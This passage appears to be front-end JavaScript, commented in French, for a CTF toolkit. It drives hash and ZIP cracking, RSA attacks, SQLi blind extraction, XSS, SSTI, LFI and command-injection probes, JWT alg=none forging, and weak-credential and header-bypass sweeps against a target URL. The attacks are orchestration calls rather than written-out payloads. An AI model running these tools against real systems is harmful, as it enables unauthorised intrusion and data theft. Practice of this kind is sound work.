// Petit bouton « envoyer en cracking (John) » à poser à côté d'un hash
// réseau (net-md5 OSPF/BGP…). Délégation gérée plus bas.
function sendJohnBtn(line) {
  if (!line) return "";
  return `<button type="button" class="send-john-btn" data-line="${escapeHtml(line)}"
    title="Envoyer vers l'onglet Cracking pour le casser avec John (net-md5)">${ic("key-round")}Envoyer en cracking</button>`;
}
document.addEventListener("click", (e) => {
  const b = e.target.closest && e.target.closest(".send-john-btn");
  if (!b) return;
  e.preventDefault(); e.stopPropagation();
  sendHashToJohn(b.dataset.line);
}, true);

// Envoie une ligne vers l'onglet Cracking et met en avant le bouton John
// (pour net-md5 & formats préfixés, non gérés par hashcat).
function sendHashToJohn(line) {
  if (typeof switchTab === "function") switchTab("cracking");
  let tries = 0;
  (function apply() {
    const ta = $("#crack-hash");
    if (!ta) { if (tries++ < 40) return void setTimeout(apply, 60); return; }
    ta.value = line;
    ta.scrollIntoView({ behavior: "smooth", block: "center" });
    ta.classList.add("flash"); setTimeout(() => ta.classList.remove("flash"), 1200);
    const john = $("#hc-john");
    if (john) { john.classList.add("flash"); setTimeout(() => john.classList.remove("flash"), 1600); }
    showToast(`${ic("key-round")}Hash prêt dans Cracking. Choisis une wordlist puis clique <b>Cracker avec John</b>.`, 5000, "ok");
  })();
}

$("#btn-crack-zip")?.addEventListener("click", async () => {
  if (!requireChallenge()) return;
  const relpath = $("#crack-zip-file").value;
  if (!relpath) { alert("Choisis un fichier ZIP."); return; }
  const out = $("#crack-zip-out"); out.textContent = "…";
  const q = { relpath };
  const wl = $("#crack-zip-wl").value; if (wl) q.wordlist = wl;
  try { out.textContent = formatResult(await API.post(`/api/cracking/${enc(state.ctf)}/${enc(state.cat)}/${enc(state.chall)}/zip-crack`, null, q)); }
  catch (e) { out.textContent = "Erreur: " + e.message; }
});

// ── CRYPTO ───────────────────────────────────────────────────────────
function cryptoText() { return $("#crypto-input").value; }
function setCryptoOut(v) { $("#crypto-output").textContent = formatResult(v); }

$("#btn-decode-attempts").addEventListener("click", async () => {
  try { setCryptoOut(await API.post("/api/crypto/decode-attempts", { text: cryptoText() })); }
  catch (e) { setCryptoOut("Erreur: " + e.message); }
});
$("#btn-xor-brute").addEventListener("click", async () => {
  try { setCryptoOut(await API.post("/api/crypto/xor-bruteforce", { text: cryptoText() })); }
  catch (e) { setCryptoOut("Erreur: " + e.message); }
});
$("#btn-xor-keylen").addEventListener("click", async () => {
  try { setCryptoOut(await API.post("/api/crypto/xor-keylen-guess", { text: cryptoText() })); }
  catch (e) { setCryptoOut("Erreur: " + e.message); }
});
$("#btn-freq").addEventListener("click", async () => {
  try { setCryptoOut(await API.post("/api/crypto/freq-analysis", { text: cryptoText() })); }
  catch (e) { setCryptoOut("Erreur: " + e.message); }
});
$("#btn-hashid").addEventListener("click", async () => {
  try { setCryptoOut(await API.post("/api/crypto/hashid", { text: cryptoText() })); }
  catch (e) { setCryptoOut("Erreur: " + e.message); }
});
$("#btn-hash-calc").addEventListener("click", async () => {
  try { setCryptoOut(await API.post("/api/crypto/hash", { text: cryptoText() })); }
  catch (e) { setCryptoOut("Erreur: " + e.message); }
});
$("#btn-crack").addEventListener("click", async () => {
  try { setCryptoOut(await API.post("/api/crypto/crack", { hash_value: cryptoText() })); }
  catch (e) { setCryptoOut("Erreur: " + e.message); }
});

// Handler délégué : toute tuile .tile[data-api] de la vue crypto poste
// { text } vers son endpoint et affiche le résultat. Ajouter un outil = une
// ligne HTML, aucun listener de plus (et la palette l'indexe tout seul).
$("#view-crypto").addEventListener("click", async (ev) => {
  const btn = ev.target.closest("button.tile[data-api]");
  if (!btn) return;
  setCryptoOut("…");
  try { setCryptoOut(await API.post(btn.dataset.api, { text: cryptoText() })); }
  catch (e) { setCryptoOut("Erreur: " + e.message); }
});
$("#btn-vig-decode").addEventListener("click", async () => {
  try { setCryptoOut(await API.post("/api/crypto/vigenere", { text: cryptoText(), key: $("#vig-key").value, decode: true })); }
  catch (e) { setCryptoOut("Erreur: " + e.message); }
});
$("#btn-vig-encode").addEventListener("click", async () => {
  try { setCryptoOut(await API.post("/api/crypto/vigenere", { text: cryptoText(), key: $("#vig-key").value, decode: false })); }
  catch (e) { setCryptoOut("Erreur: " + e.message); }
});
$("#btn-rsa").addEventListener("click", async () => {
  const n = $("#rsa-n").value, e_ = $("#rsa-e").value || "65537", c = $("#rsa-c").value || undefined;
  try { $("#rsa-output").textContent = formatResult(await API.post("/api/crypto/rsactftool", null, { n, e: e_, c })); }
  catch (e) { $("#rsa-output").textContent = "Erreur: " + e.message; }
});

function linesToArray(id) {
  return $(id).value.split("\n").map(s => s.trim()).filter(Boolean);
}

document.querySelectorAll("[data-rsa2]").forEach(btn => btn.addEventListener("click", async () => {
  const kind = btn.dataset.rsa2;
  const out = $("#rsa2-output");
  out.textContent = "…";
  try {
    let r;
    switch (kind) {
      case "wiener":
        r = await API.post("/api/crypto/rsa/wiener", { n: $("#rsa2-wiener-n").value, e: $("#rsa2-wiener-e").value });
        break;
      case "fermat":
        r = await API.post("/api/crypto/rsa/fermat", {
          n: $("#rsa2-fermat-n").value,
          max_steps: parseInt($("#rsa2-fermat-steps").value, 10) || 2_000_000,
        });
        break;
      case "common-modulus":
        r = await API.post("/api/crypto/rsa/common-modulus", {
          n: $("#rsa2-cm-n").value, e1: $("#rsa2-cm-e1").value, c1: $("#rsa2-cm-c1").value,
          e2: $("#rsa2-cm-e2").value, c2: $("#rsa2-cm-c2").value,
        });
        break;
      case "batch-gcd":
        r = await API.post("/api/crypto/rsa/batch-gcd", { ns: linesToArray("#rsa2-batch-ns") });
        break;
      case "hastad":
        r = await API.post("/api/crypto/rsa/hastad", {
          ns: linesToArray("#rsa2-hastad-ns"), cs: linesToArray("#rsa2-hastad-cs"),
          e: parseInt($("#rsa2-hastad-e").value, 10) || 3,
        });
        break;
      case "small-e":
        r = await API.post("/api/crypto/rsa/small-e", {
          n: $("#rsa2-se-n").value, e: parseInt($("#rsa2-se-e").value, 10) || 3, c: $("#rsa2-se-c").value,
        });
        break;
    }
    out.textContent = formatResult(r);
  } catch (e) { out.textContent = "Erreur: " + e.message; }
}));

// ── WEB ──────────────────────────────────────────────────────────────
function setWebOut(v) { $("#web-output").textContent = formatResult(v); }

let fuzzWordlistKeys = [];
async function loadWordlists() {
  const wl = await API.get("/api/web/wordlists");
  fuzzWordlistKeys = Object.keys(wl);
  const sel = $("#fuzz-wordlist");
  if (sel) {
    sel.innerHTML = fuzzWordlistKeys.map(k => `<option value="${k}">${k}</option>`).join("")
      || `<option value="">(aucune trouvée — installe seclists)</option>`;
  }
}

function viaCaido() { return $("#via-caido").checked; }

async function refreshCaidoStatus() {
  const el = $("#caido-status");
  try {
    const s = await API.get("/api/web/caido/status");
    el.className = "status " + (s.reachable ? "connected" : "error");
    el.textContent = s.reachable ? `lié (${s.address})` : (s.hint || "non joignable");
    return s;
  } catch (e) {
    el.className = "status error";
    el.textContent = "erreur";
  }
}
$("#btn-link-caido").addEventListener("click", async () => {
  const el = $("#caido-status");
  el.className = "status"; el.textContent = "lancement…";
  try {
    const r = await API.post("/api/web/caido/launch");
    el.className = "status " + (r.reachable ? "connected" : "error");
    el.textContent = r.reachable ? `lié (${r.address})` : (r.hint || "pas encore joignable");
    if (r.reachable) $("#via-caido").checked = true;
  } catch (e) { el.className = "status error"; el.textContent = "erreur: " + e.message; }
});

$("#btn-caido-send").addEventListener("click", async () => {
  try { setWebOut(await API.post("/api/web/caido/send", { url: $("#web-url").value })); }
  catch (e) { setWebOut("Erreur: " + e.message); }
});

// ── Sélecteur d'outil web : un seul panneau visible à la fois, choisi
// librement à gauche -- plus d'étapes imposées (headers/JWT/SQLi/XSS
// stockée/catcher/outils avancés sont utilisables dès le départ, pas
// seulement après avoir analysé une page). ──────────────────────────
function showWebTool(name) {
  $$(".web-tool-btn").forEach(b => b.classList.toggle("active", b.dataset.tool === name));
  $$(".web-tool-panel").forEach(p => { p.style.display = p.dataset.panel === name ? "" : "none"; });
  $(`#web-panel-${name}`)?.scrollIntoView({ behavior: "smooth", block: "start" });
}
$$(".web-tool-btn").forEach(b => b.addEventListener("click", () => showWebTool(b.dataset.tool)));

// ── Où attaquer : raccourci qui ouvre directement le bon outil à gauche,
// plutôt qu'un vrai pipeline de données entre "lieu" et "outil" -- le but
// est juste de ne plus avoir à deviner où chercher. ─────────────────────
$$(".web-target-btn").forEach(b => b.addEventListener("click", () => {
  $$(".web-target-btn").forEach(x => x.classList.toggle("active", x === b));
  const loc = b.dataset.targetLoc;
  if (loc === "url") { $("#web-url").focus(); showWebTool("scan"); }
  else if (loc === "param") { showWebTool("scan"); }
  else if (loc === "cookie" || loc === "header") { showWebTool("headers"); $("#hdr-custom").focus(); }
}));

// ── Flux "en direct" : montre les appels /api/web/* en cours pendant
// qu'on est sur l'onglet Web -- un indicateur discret plutôt qu'un journal
// complet, pour voir que quelque chose tourne sans noyer l'écran. ───────
const webLiveCalls = new Map();
function renderWebLiveFeed() {
  const el = $("#web-live-feed");
  if (!el) return;
  if (!webLiveCalls.size) { el.innerHTML = `<span class="muted" id="web-live-empty">Rien en cours.</span>`; return; }
  el.innerHTML = [...webLiveCalls.values()].map(c =>
    `<span class="web-live-item ${c.phase}">${c.phase === "start" ? ic("loader-circle", "ic-spin") : c.phase === "error" ? ic("x") : ic("check")} ${c.method} ${escapeHtml(c.path)}</span>`
  ).join("");
}
API.onActivity = (ev) => {
  if (!ev.path.startsWith("/api/web/")) return;
  if (!$("#view-web")?.classList.contains("active")) return;
  webLiveCalls.set(ev.id, ev);
  renderWebLiveFeed();
  // Une requête terminée reste visible un instant (comme une ligne de log)
  // au lieu de disparaître aussitôt -- sinon une requête rapide (souvent
  // <100ms) ne se voit jamais, ce qui revient à ne rien afficher du tout.
  if (ev.phase !== "start") {
    setTimeout(() => { webLiveCalls.delete(ev.id); renderWebLiveFeed(); }, 4000);
  }
};

// ── Analyse de page + choix du point à tester ───────────────────────
let webCandidates = [];
let webSelected = null;
let webSinkHints = [];

$("#btn-web-scan").addEventListener("click", async () => {
  const summary = $("#web-scan-summary");
  $("#web-step2").style.display = "none";
  $("#web-step3").style.display = "none";
  summary.textContent = "Analyse en cours…";
  $("#web-step2").style.display = "block";
  try {
    const r = await API.post("/api/web/scan", { url: $("#web-url").value, via_caido: viaCaido() });
    webCandidates = r.candidates || [];
    webSinkHints = r.sink_hints || [];
    const bits = [];
    if (r.title) bits.push(`titre : "${escapeHtml(r.title)}"`);
    bits.push(`statut ${r.status}`);
    if (r.server) bits.push(`serveur : ${escapeHtml(r.server)}`);
    bits.push(`${r.forms_count} formulaire(s)`, `${r.query_params_count} paramètre(s) d'URL`);
    let html = bits.join(" · ");
    if ((r.flag_candidates || []).length) {
      html = `<div class="step-flag"><span class="num" style="background:var(--ok);border-color:var(--ok)">${ic("check")}</span><span class="txt">Flag trouvé dans la page : ${escapeHtml(r.flag_candidates[0])} ${flagWrapBtn(r.flag_candidates[0])}</span></div>` + html;
    } else if ((r.hints || []).length) {
      html = `<div class="step-flag"><span class="num" style="background:var(--ok);border-color:var(--ok)">${ic("check")}</span><span class="txt">Indice trouvé dans la page : ${escapeHtml(r.hints.join(" / "))}</span></div>` + html;
    }
    summary.innerHTML = html;
    renderWebCandidates();
    renderSinkHints();
    openWebPreview();
    if (!$("#xss-chain-auto-url").value.trim()) $("#xss-chain-auto-url").value = $("#web-url").value.trim();
    refreshAttackFamilyFields();
  } catch (e) { summary.textContent = "Erreur: " + e.message; }
});

function renderSinkHints() {
  const el = $("#web-sink-hints");
  if (!webSinkHints.length) { el.innerHTML = ""; return; }
  el.innerHTML = "Pages qui sentent l'export/admin (clic = ajouter en URL à vérifier) : " +
    webSinkHints.map(h => `<button type="button" class="btn-link sink-hint-add" data-url="${escapeHtml(h.url)}">${escapeHtml(h.text || h.url)}</button>`).join(" · ");
  el.querySelectorAll(".sink-hint-add").forEach(b => b.addEventListener("click", () => {
    const ta = $("#xss-echo-urls");
    const lines = ta.value.split("\n").map(l => l.trim()).filter(Boolean);
    if (!lines.includes(b.dataset.url)) lines.push(b.dataset.url);
    ta.value = lines.join("\n");
  }));
}

function buildProxyUrl(rawUrl) { return "/api/web/proxy?url=" + encodeURIComponent(rawUrl); }
function targetFromProxyUrl(maybeProxyUrl) {
  if (!maybeProxyUrl) return null;
  try {
    const u = new URL(maybeProxyUrl, location.origin);
    return u.searchParams.get("url") || null;
  } catch (e) { return null; }
}

function navigateBrowserPreview(url) {
  if (!url) return;
  $("#web-preview-empty").style.display = "none";
  const frame = $("#web-preview-frame");
  frame.style.display = "block";
  frame.src = buildProxyUrl(url);
  $("#browser-address").value = url;
}
function openWebPreview() { navigateBrowserPreview($("#web-url").value.trim()); }
$("#btn-web-load").addEventListener("click", openWebPreview);
$("#btn-browser-go").addEventListener("click", () => navigateBrowserPreview($("#browser-address").value.trim()));
$("#browser-address").addEventListener("keydown", (e) => {
  if (e.key === "Enter") navigateBrowserPreview($("#browser-address").value.trim());
});
$("#btn-browser-reload").addEventListener("click", () => {
  const frame = $("#web-preview-frame");
  if (frame.src) frame.src = frame.src;
});
$("#btn-browser-back").addEventListener("click", () => {
  try { $("#web-preview-frame").contentWindow.history.back(); } catch (e) { /* cadre bloqué -- rien à faire */ }
});
$("#btn-browser-fwd").addEventListener("click", () => {
  try { $("#web-preview-frame").contentWindow.history.forward(); } catch (e) { /* cadre bloqué -- rien à faire */ }
});

// ── Mode sélection : clique un champ/lien DANS la page proxyée pour
// désigner le point à tester -- la page proxyée signale l'élément cliqué
// par postMessage (voir web_tools._PROXY_CLICK_SCRIPT), on le transforme en
// candidat exactement comme ceux que le scan fournit, pour réutiliser toute
// la chaîne déjà en place (étape 3, lanceur unifié...).
let pickModeOn = false;
$("#btn-pick-mode").addEventListener("click", () => {
  pickModeOn = !pickModeOn;
  $("#btn-pick-mode").classList.toggle("primary", pickModeOn);
  $("#pick-mode-status").textContent = pickModeOn ? "activé -- clique un champ ou un lien dans la page" : "";
  const frame = $("#web-preview-frame");
  if (frame.contentWindow) frame.contentWindow.postMessage({ type: "ctftk-set-pick-mode", on: pickModeOn }, "*");
});
// la page rechargée après navigation perd l'état du mode -- le lui redit au chargement
$("#web-preview-frame").addEventListener("load", () => {
  const frame = $("#web-preview-frame");
  if (pickModeOn && frame.contentWindow) frame.contentWindow.postMessage({ type: "ctftk-set-pick-mode", on: true }, "*");
});
window.addEventListener("message", (e) => {
  if (!e.data || e.data.type !== "ctftk-picked") return;
  const d = e.data;
  if (d.kind === "form-field" && d.formAction) {
    const actionUrl = targetFromProxyUrl(d.formAction) || d.formAction;
    const method = (d.formMethod || "GET").toUpperCase();
    const fields = d.formFields || [];
    const chosenName = d.fieldName;
    if (method === "GET") {
      const u = new URL(actionUrl);
      for (const f of fields) u.searchParams.set(f.name, f.name === chosenName ? "{PAYLOAD}" : f.value);
      selectWebCandidate({
        name: chosenName || "champ", description: `champ "${chosenName}" (cliqué dans la page, GET)`,
        url_template: u.toString(), method: "GET", data_template: null,
      });
    } else {
      const parts = fields.map(f => `${encodeURIComponent(f.name)}=${f.name === chosenName ? "{PAYLOAD}" : encodeURIComponent(f.value)}`);
      selectWebCandidate({
        name: chosenName || "champ", description: `champ "${chosenName}" (cliqué dans la page, POST)`,
        url_template: actionUrl, method: "POST", data_template: parts.join("&"),
      });
    }
  } else if (d.kind === "link" && d.rawHref) {
    const target = targetFromProxyUrl(d.rawHref) || d.rawHref;
    selectWebCandidate({
      name: "lien", description: `lien cliqué : ${d.text || target}`,
      url_template: target, method: "GET", data_template: null,
    });
  }
});
$("#btn-bypass-sweep").addEventListener("click", async () => {
  const url = $("#web-url").value.trim();
  if (!url) { alert("Indique d'abord une URL (étape 1)."); return; }
  const out = $("#bypass-sweep-output");
  out.textContent = "Essai des en-têtes de contournement courants…";
  try {
    const r = await API.post("/api/web/bypass-sweep", { url, via_caido: viaCaido() });
    out.textContent = formatResult(r);
  } catch (e) { out.textContent = "Erreur: " + e.message; }
});
$("#btn-weak-auth-sweep").addEventListener("click", async () => {
  const url = $("#web-url").value.trim();
  if (!url) { alert("Indique d'abord une URL (étape 1)."); return; }
  const out = $("#weak-auth-sweep-output");
  out.textContent = "Essai des identifiants courants (Basic Auth ou formulaire de connexion)…";
  try {
    const r = await API.post("/api/web/weak-auth-sweep", { url, via_caido: viaCaido() });
    out.textContent = formatResult(r);
  } catch (e) { out.textContent = "Erreur: " + e.message; }
});
$("#btn-send-headers").addEventListener("click", async () => {
  const url = $("#web-url").value.trim();
  if (!url) { alert("Indique d'abord une URL (étape 1)."); return; }
  const headers = {};
  if ($("#hdr-xff").checked && $("#hdr-xff-val").value) headers["X-Forwarded-For"] = $("#hdr-xff-val").value;
  if ($("#hdr-ua").checked && $("#hdr-ua-val").value) headers["User-Agent"] = $("#hdr-ua-val").value;
  if ($("#hdr-referer").checked && $("#hdr-referer-val").value) headers["Referer"] = $("#hdr-referer-val").value;
  if ($("#hdr-auth").checked && $("#hdr-auth-val").value) {
    headers["Authorization"] = "Basic " + btoa($("#hdr-auth-val").value);
  }
  for (const line of $("#hdr-custom").value.split("\n")) {
    const i = line.indexOf(":");
    if (i > 0) headers[line.slice(0, i).trim()] = line.slice(i + 1).trim();
  }
  const out = $("#headers-output");
  out.textContent = "…";
  try {
    const r = await API.post("/api/web/request", {
      url, method: $("#hdr-method").value, data: $("#hdr-data").value || null,
      headers, via_caido: viaCaido(),
      save_as: $("#hdr-save-as").value.trim() || null,
      ctf: state.ctf || null, cat: state.cat || null, chall: state.chall || null,
    });
    out.textContent = formatResult(r);
  } catch (e) { out.textContent = "Erreur: " + e.message; }
});

$("#btn-copy-curl-url").addEventListener("click", (e) => {
  const url = $("#web-url").value.trim();
  if (!url) { alert("Indique d'abord une URL."); return; }
  copyToClipboard(buildCurlCommand({ url }), e.currentTarget);
});
$("#btn-probe-cmdi").addEventListener("click", async () => {
  if (!webSelected) { alert("Choisis d'abord un point à tester (étape 2)."); return; }
  const out = $("#web-probe-output");
  out.textContent = "Test en cours (délais volontaires, ~15s)…";
  try {
    const r = await API.post("/api/web/cmdi/test", { ...injectionCommon(), delay: 3 });
    const hits = r.results.filter(x => x.likely_vulnerable);
    out.textContent = hits.length
      ? `Injection de commande probable (${hits.length} payload(s) ont ralenti la réponse comme attendu) :\n` + formatResult(r)
      : "Aucun ralentissement caractéristique -- probablement pas d'injection de commande ici.\n" + formatResult(r);
  } catch (e) { out.textContent = "Erreur: " + e.message; }
});

$("#btn-copy-curl-point").addEventListener("click", (e) => {
  if (!webSelected) { alert("Choisis d'abord un point à tester (étape 2)."); return; }
  const cmd = buildCurlCommand({
    url: webSelected.url_template, method: webSelected.method, data: webSelected.data_template,
  });
  copyToClipboard(cmd, e.currentTarget);
});
$("#btn-copy-curl-sqli").addEventListener("click", (e) => {
  const url = $("#sqli-url").value.trim();
  if (!url) { alert("Indique d'abord une URL (ci-dessus)."); return; }
  const cmd = buildCurlCommand({
    url, method: $("#sqli-method").value, data: $("#sqli-data").value || null,
    cookie: $("#sqli-cookie").value || null,
  });
  copyToClipboard(cmd, e.currentTarget);
});
$("#btn-web-open-tab").addEventListener("click", () => {
  const url = $("#browser-address").value.trim() || $("#web-url").value.trim();
  if (!url) { alert("Indique d'abord une URL."); return; }
  window.open(url, "_blank", "noopener");
});

function renderWebCandidates() {
  const grid = $("#web-candidates");
  const none = $("#web-no-candidates");
  if (!webCandidates.length) {
    grid.innerHTML = "";
    none.style.display = "block";
    return;
  }
  none.style.display = "none";
  grid.innerHTML = webCandidates.map((c, i) => `
    <button type="button" class="tile web-pick-point" data-i="${i}">
      <span class="wp-badge">${escapeHtml(c.method)}</span>
      <span class="tile-title">${escapeHtml(c.name)}</span>
      <span class="tile-sub">${escapeHtml(c.description)}</span>
    </button>`).join("");
  grid.querySelectorAll(".web-pick-point").forEach(b => b.addEventListener("click", () => {
    grid.querySelectorAll(".web-pick-point").forEach(x => x.classList.toggle("active", x === b));
    selectWebCandidate(webCandidates[parseInt(b.dataset.i, 10)]);
  }));
}

// Montre NOIR SUR BLANC où part le payload : méthode, nom du point, et le
// gabarit d'URL/corps avec {PAYLOAD} surligné à l'emplacement exact.
function renderTargetBanner(c) {
  const mark = (s) => escapeHtml(s).replace(/\{PAYLOAD\}/g, '<mark class="pl">{PAYLOAD}</mark>');
  const rows = [`<div class="tb-line"><span class="tb-k">URL</span><code>${mark(c.url_template)}</code></div>`];
  if (c.data_template) rows.push(`<div class="tb-line"><span class="tb-k">corps</span><code>${mark(c.data_template)}</code></div>`);
  $("#web-target-banner").innerHTML =
    `<div class="tb-head"><span class="tb-method">${escapeHtml(c.method)}</span>`
    + `<span class="tb-name">${escapeHtml(c.name)}</span>`
    + `<span class="tb-kind">${escapeHtml(c.kind || "")}</span></div>`
    + rows.join("")
    + `<div class="tb-note">Le payload remplace <code>{PAYLOAD}</code>. Lance une attaque ci-dessous : aucun payload à écrire.</div>`;
}

function selectWebCandidate(c) {
  webSelected = c;
  renderTargetBanner(c);
  $("#web-step3").style.display = "block";
  $("#web-probe-output").textContent = "";
  // ces mêmes champs alimentent aussi les cartes avancées SQLi / autres injections
  $("#sqli-url").value = c.url_template;
  $("#sqli-method").value = c.method;
  $("#sqli-data").value = c.data_template || "";
  refreshAttackFamilyFields();
}

$("#btn-probe-point").addEventListener("click", async () => {
  if (!webSelected) return;
  const out = $("#web-probe-output");
  out.textContent = "Test en cours…";
  try {
    const common = injectionCommon();
    const [xss, ssti, lfi] = await Promise.all([
      API.post("/api/web/xss/test", common),
      API.post("/api/web/ssti/test", common),
      API.post("/api/web/lfi/test", common),
    ]);
    const xssHit = xss.results.some(r => r.reflected_unescaped);
    const sstiHit = ssti.results.filter(r => r.evaluated).map(r => r.engine);
    const lfiHit = lfi.results.filter(r => r.markers_found.length);
    const lines = [];
    lines.push(xssHit ? "XSS : payload reflété sans échappement -- piste sérieuse, vérifie dans la carte « Autres injections » quel payload exactement."
                       : "XSS : pas de réflexion IMMÉDIATE -- ça ne veut PAS dire qu'il n'y a pas d'XSS : "
                         + "beaucoup de challenges stockent la valeur et ne l'affichent que sur une autre page "
                         + "(profil, admin, export...). Clique « Chercher une XSS stockée » ci-dessous pour vérifier ce cas.");
    lines.push(sstiHit.length ? `SSTI : évalué par le(s) moteur(s) : ${sstiHit.join(", ")} -- piste sérieuse.`
                               : "SSTI : aucun polyglotte évalué.");
    lines.push(lfiHit.length ? `LFI : marqueur(s) trouvé(s) avec ${lfiHit.length} payload(s) -- piste sérieuse, regarde « Autres injections » pour le payload exact.`
                              : "LFI : aucun marqueur de fichier système trouvé.");
    lines.push("");
    lines.push("Paramètre qui ressemble à un identifiant/nombre (id, uid...) ? Clique « Configurer l'extraction SQL avancée » ci-dessus pour tester une injection SQL aveugle.");
    out.textContent = lines.join("\n");
  } catch (e) { out.textContent = "Erreur: " + e.message; }
});

function storedProbeBody() {
  return {
    ...injectionCommon(),
    source_page: $("#web-url").value.trim(),
    echo_urls: $("#xss-echo-urls").value.split("\n").map(l => l.trim()).filter(Boolean),
  };
}
$("#btn-xss-probe-stored").addEventListener("click", async () => {
  if (!webSelected) return;
  const out = $("#xss-stored-output");
  out.textContent = "Soumission du marqueur puis vérification de plusieurs pages…";
  try { out.textContent = formatResult(await API.post("/api/web/xss/probe-stored", storedProbeBody())); }
  catch (e) { out.textContent = "Erreur: " + e.message; }
});
$("#btn-ssti-probe-stored").addEventListener("click", async () => {
  if (!webSelected) return;
  const out = $("#xss-stored-output");
  out.textContent = "Test des 6 moteurs de template, soumission + vérification de plusieurs pages (peut prendre 10-20s)…";
  try { out.textContent = formatResult(await API.post("/api/web/ssti/probe-stored", storedProbeBody())); }
  catch (e) { out.textContent = "Erreur: " + e.message; }
});

$("#btn-probe-sqli-auto").addEventListener("click", async () => {
  if (!webSelected) return;
  const out = $("#web-probe-output");
  out.textContent = "SQLi : détection de la signature + extraction si une faille est trouvée (peut prendre quelques secondes)…";
  try { out.textContent = formatResult(await API.post("/api/web/sqli/auto-detect", injectionCommon())); }
  catch (e) { out.textContent = "Erreur: " + e.message; }
});

$("#btn-reveal-sqli").addEventListener("click", () => showWebTool("injections"));

// ── SQLi aveugle / autres injections / JWT ──────────────────────────
function sqliCommon() {
  return {
    url_template: $("#sqli-url").value,
    method: $("#sqli-method").value,
    data_template: $("#sqli-data").value || null,
    cookie: $("#sqli-cookie").value || null,
    via_caido: viaCaido(),
  };
}

$("#btn-sqli-auto").addEventListener("click", async () => {
  const out = $("#sqli-auto-output");
  out.textContent = "Détection du wrapper (signature d'erreur puis sweep booléen) puis extraction…";
  try {
    const r = await API.post("/api/web/sqli/auto-detect", {
      ...sqliCommon(),
      base_value: $("#sqli-base").value,
      engine: $("#sqli-engine").value,
      query: $("#sqli-query").value,
    });
    out.textContent = formatResult(r);
    // pré-remplit la section manuelle avec ce qui a été trouvé, pour pouvoir
    // relancer une extraction différente (autre query) sans tout refaire.
    if (r.wrapper) {
      $("#sqli-wrapper").value = r.wrapper;
      $("#sqli-oracle-mode").value = r.oracle_mode;
      if (r.true_len != null) $("#sqli-true-len").value = r.true_len;
      if (r.false_len != null) $("#sqli-false-len").value = r.false_len;
      if (r.true_marker) $("#sqli-marker").value = r.true_marker;
    }
  } catch (e) { out.textContent = "Erreur: " + e.message; }
});

$("#btn-sqli-calibrate").addEventListener("click", async () => {
  const out = $("#sqli-calibrate-output");
  out.textContent = "…";
  try {
    const r = await API.post("/api/web/sqli/calibrate", {
      ...sqliCommon(),
      true_payload: $("#sqli-true-payload").value,
      false_payload: $("#sqli-false-payload").value,
    });
    out.textContent = formatResult(r);
    // pré-remplit l'extraction avec les longueurs trouvées
    $("#sqli-true-len").value = r.true_response.length;
    $("#sqli-false-len").value = r.false_response.length;
    $("#sqli-oracle-mode").value = r.suggested_oracle_mode;
    if (r.marker_candidates_true_only[0]) $("#sqli-marker").value = r.marker_candidates_true_only[0];
  } catch (e) { out.textContent = "Erreur: " + e.message; }
});

$("#btn-sqli-extract").addEventListener("click", async () => {
  const out = $("#sqli-extract-output");
  out.textContent = "Extraction en cours (peut prendre jusqu'à 1-2 min)…";
  try {
    const r = await API.post("/api/web/sqli/blind-extract", {
      ...sqliCommon(),
      engine: $("#sqli-engine").value,
      wrapper: $("#sqli-wrapper").value,
      base_value: $("#sqli-base").value,
      query: $("#sqli-query").value,
      max_length: parseInt($("#sqli-maxlen").value, 10) || 64,
      time_based: $("#sqli-time-based").checked,
      time_based_delay: parseFloat($("#sqli-delay").value) || 2,
      oracle_mode: $("#sqli-oracle-mode").value,
      true_marker: $("#sqli-marker").value || null,
      true_len: $("#sqli-true-len").value ? parseInt($("#sqli-true-len").value, 10) : null,
      false_len: $("#sqli-false-len").value ? parseInt($("#sqli-false-len").value, 10) : null,
      time_threshold: parseFloat($("#sqli-time-threshold").value) || 1.5,
    });
    out.textContent = formatResult(r);
  } catch (e) { out.textContent = "Erreur: " + e.message; }
});

function injectionCommon() {
  return {
    url_template: $("#sqli-url").value,
    method: $("#sqli-method").value,
    data_template: $("#sqli-data").value || null,
    cookie: $("#sqli-cookie").value || null,
    via_caido: viaCaido(),
  };
}
$("#btn-xss-test").addEventListener("click", async () => {
  const out = $("#injections-output"); out.textContent = "…";
  try { out.textContent = formatResult(await API.post("/api/web/xss/test", injectionCommon())); }
  catch (e) { out.textContent = "Erreur: " + e.message; }
});
$("#btn-ssti-test").addEventListener("click", async () => {
  const out = $("#injections-output"); out.textContent = "…";
  try { out.textContent = formatResult(await API.post("/api/web/ssti/test", injectionCommon())); }
  catch (e) { out.textContent = "Erreur: " + e.message; }
});
$("#btn-lfi-test").addEventListener("click", async () => {
  const out = $("#injections-output"); out.textContent = "…";
  try { out.textContent = formatResult(await API.post("/api/web/lfi/test", injectionCommon())); }
  catch (e) { out.textContent = "Erreur: " + e.message; }
});
$("#btn-cmdi-test").addEventListener("click", async () => {
  const out = $("#injections-output"); out.textContent = "Test en cours (délais volontaires)…";
  try {
    out.textContent = formatResult(await API.post("/api/web/cmdi/test", {
      ...injectionCommon(), delay: parseFloat($("#cmdi-delay").value) || 3,
    }));
  } catch (e) { out.textContent = "Erreur: " + e.message; }
});

$("#btn-jwt-decode").addEventListener("click", async () => {
  const out = $("#jwt-output"); out.textContent = "…";
  try { out.textContent = formatResult(await API.post("/api/web/jwt/decode", { token: $("#jwt-token").value })); }
  catch (e) { out.textContent = "Erreur: " + e.message; }
});
$("#btn-jwt-forge-none").addEventListener("click", async () => {
  const out = $("#jwt-output"); out.textContent = "…";
  try {
    const decoded = await API.post("/api/web/jwt/decode", { token: $("#jwt-token").value });
    const r = await API.post("/api/web/jwt/forge-alg-none", { payload: decoded.payload });
    out.textContent = "Nouveau token (alg=none) :\n" + r.token;
  } catch (e) { out.textContent = "Erreur: " + e.message; }
});
$("#btn-jwt-crack").addEventListener("click", async () => {
  const out = $("#jwt-output"); out.textContent = "Cassage en cours…";
  try { out.textContent = formatResult(await API.post("/api/web/jwt/crack", { token: $("#jwt-token").value })); }
  catch (e) { out.textContent = "Erreur: " + e.message; }
});

$("#btn-xss-chain-auto").addEventListener("click", async () => {
  const out = $("#xss-chain-output");
  const url = $("#xss-chain-auto-url").value.trim();
  const lfi = $("#xss-chain-lfi").value.trim();
  const ssrf = $("#xss-chain-ssrf").value.trim();
  if (!url) { alert("Donne l'URL où le champ stocké doit ressortir (export, profil, generate.php...)."); return; }
  if (!lfi && !ssrf) { alert("Donne un fichier à lire (ex: /flag.txt) ou une URL à atteindre (SSRF)."); return; }
  out.textContent = "Découverte du site (inscription, connexion) puis exécution…";
  try {
    const r = await API.post("/api/web/xss-chain-auto", {
      url, lfi_path: lfi || null, ssrf_url: lfi ? null : (ssrf || null),
